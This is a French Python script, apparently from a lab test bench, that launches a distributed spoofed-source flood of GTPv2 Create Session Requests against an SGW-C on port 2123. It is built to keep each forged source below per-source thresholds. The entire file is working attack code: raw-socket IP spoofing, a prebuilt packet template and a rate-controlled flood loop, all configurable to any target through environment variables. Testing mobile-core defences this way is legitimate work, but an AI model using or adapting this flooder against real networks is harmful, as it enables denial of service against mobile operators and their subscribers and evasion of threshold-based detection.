#!/usr/bin/env python3
"""
Banc d'essai GTPC Secure — ATTAQUE DISTRIBUÉE sur le plan GTP-C (S11).

Principe : au lieu d'inonder depuis une seule adresse (vite repérée et bloquée),
l'attaquant répartit son flot sur de NOMBREUSES adresses sources usurpées. Chaque
source, prise seule, reste SOUS le seuil individuel (elle passe inaperçue) ; c'est
leur DÉBIT CUMULÉ et leur NOMBRE simultané qui révèlent l'attaque.

Prérequis : root (IP source usurpée -> raw socket).
    sudo python3 attaque_distribuee.py

Variables d'environnement :
  CIBLE   IP du SGW-C (défaut 172.22.0.5)
  SOURCES nombre d'adresses sources usurpées (défaut 60)
  DEBIT   débit CUMULÉ visé, en CSR/s toutes sources (défaut 400)
  DUREE   durée en secondes (défaut 0 = jusqu'à Ctrl+C)
  BASE    préfixe /24 des sources usurpées (défaut 203.0.113)
"""
import os
import socket
import sys
import time

try:
    from scapy.all import IP, UDP, conf
    from scapy.contrib.gtp_v2 import GTPHeader
except Exception as e:
    sys.exit("Scapy requis : %s" % e)

CIBLE = os.getenv("CIBLE", "172.22.0.5")
PORT = 2123
SOURCES = max(4, min(254, int(os.getenv("SOURCES", "60"))))
DEBIT = int(os.getenv("DEBIT", "400"))
DUREE = float(os.getenv("DUREE", "0"))
BASE = os.getenv("BASE", "203.0.113")

TEMPLATE = bytes.fromhex("0100080000010121436587f04b000800534309608937133556000d001800f110000100f11000019b015300030000f11052000100064d000a0000100000000002000000570009008a000000adac160009570009018700000000ac1600074700090008696e7465726e6574800001000063000100014f00050001000000007f0001000048000800000f4240000f42405d001f0049000100055000160061090000000000000000000000000000000000000000720002000000")
IMSI_OFF = 4
TEID_OFF = 72


def tbcd(imsi):
    s = imsi if len(imsi) % 2 == 0 else imsi + "f"
    o = bytearray()
    for i in range(0, len(s), 2):
        a, b = s[i], s[i + 1]
        o.append((0xf0 | int(a, 16)) if b == "f" else ((int(b, 16) << 4) | int(a, 16)))
    return bytes(o)


def paquet(src_ip, imsi, teid, seq):
    body = bytearray(TEMPLATE)
    body[IMSI_OFF:IMSI_OFF + 8] = tbcd(imsi)
    body[TEID_OFF:TEID_OFF + 4] = teid.to_bytes(4, "big")
    gtp = bytes(GTPHeader(gtp_type=32, teid=0, seq=seq) / bytes(body))
    return bytes(IP(src=src_ip, dst=CIBLE) / UDP(sport=PORT, dport=PORT) / gtp)


def main():
    if hasattr(os, "geteuid") and os.geteuid() != 0:
        sys.exit("IP source usurpée : lance avec sudo ->  sudo python3 attaque_distribuee.py")
    conf.verb = 0

    paquets = []
    for i in range(SOURCES):
        src = f"{BASE}.{i + 1}"
        imsi = f"0010100{900000 + i:08d}"
        paquets.append(paquet(src, imsi, 0x200000 + i, i + 1))

    raw = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    raw.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)

    par_source = round(DEBIT / SOURCES, 1)
    print(f"Attaque DISTRIBUEE -> {CIBLE}:{PORT}", flush=True)
    print(f"  sources usurpees : {SOURCES}  ({BASE}.1 ... {BASE}.{SOURCES})", flush=True)
    print(f"  debit cumule vise: {DEBIT} CSR/s  (~{par_source}/s par source)", flush=True)
    print(f"  duree            : {'illimitee (Ctrl+C)' if DUREE == 0 else str(int(DUREE)) + ' s'}", flush=True)
    print("  -> chaque source est discrete ; c'est le cumul qui doit etre detecte.\n", flush=True)

    tic = 0.02
    par_salve = max(1, round(DEBIT * tic))
    idx = 0
    envoyes = 0
    t0 = time.time()
    t_aff = t0
    try:
        while DUREE == 0 or (time.time() - t0) < DUREE:
            d0 = time.time()
            for _ in range(par_salve):
                pkt = paquets[idx % SOURCES]
                try:
                    raw.sendto(pkt, (CIBLE, 0))
                    envoyes += 1
                except OSError:
                    pass
                idx += 1
            now = time.time()
            if now - t_aff >= 2:
                taux = round(envoyes / (now - t0))
                print(f"[attaque] {envoyes} CSR envoyes | ~{taux} CSR/s cumules sur {SOURCES} sources", flush=True)
                t_aff = now
            dt = time.time() - d0
            if dt < tic:
                time.sleep(tic - dt)
    except KeyboardInterrupt:
        pass

    raw.close()
    duree = max(0.1, time.time() - t0)
    print(f"\nAttaque terminee : {envoyes} CSR envoyes en {duree:.0f}s "
          f"(~{round(envoyes / duree)} CSR/s) depuis {SOURCES} sources.", flush=True)


if __name__ == "__main__":
    main()
